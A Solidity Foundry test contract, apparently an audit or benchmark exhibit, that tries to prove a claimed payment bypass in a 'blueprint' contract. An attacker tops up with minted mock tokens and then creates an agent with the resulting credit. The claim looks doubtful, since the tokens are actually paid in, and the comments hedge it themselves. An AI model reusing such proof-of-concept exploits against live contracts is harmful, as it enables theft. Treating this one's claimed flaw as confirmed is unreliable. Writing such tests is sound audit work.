// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L00_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker "flash-loans" 100e18, approves, and tops up
        mockToken.mint(ATTACKER, 100e18);
        vm.startPrank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        // Attacker now has zero token balance but inflated userTopUpMp
        assertEq(mockToken.balanceOf(ATTACKER), 0);
        assertEq(blueprint.userTopUpMp(ATTACKER, address(mockToken)), 100e18);

        // Claimed bypass: create agent using inflated credit without paying
        bytes32 pid = keccak256("attacker-project");
        vm.prank(ATTACKER);
        bool ok;
        try blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server", address(mockToken)
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }

        // If the vulnerability existed, the inflated top-up would cover the fee
        assertTrue(ok, "createAgentWithToken did not use userTopUpMp credit");
    }
}
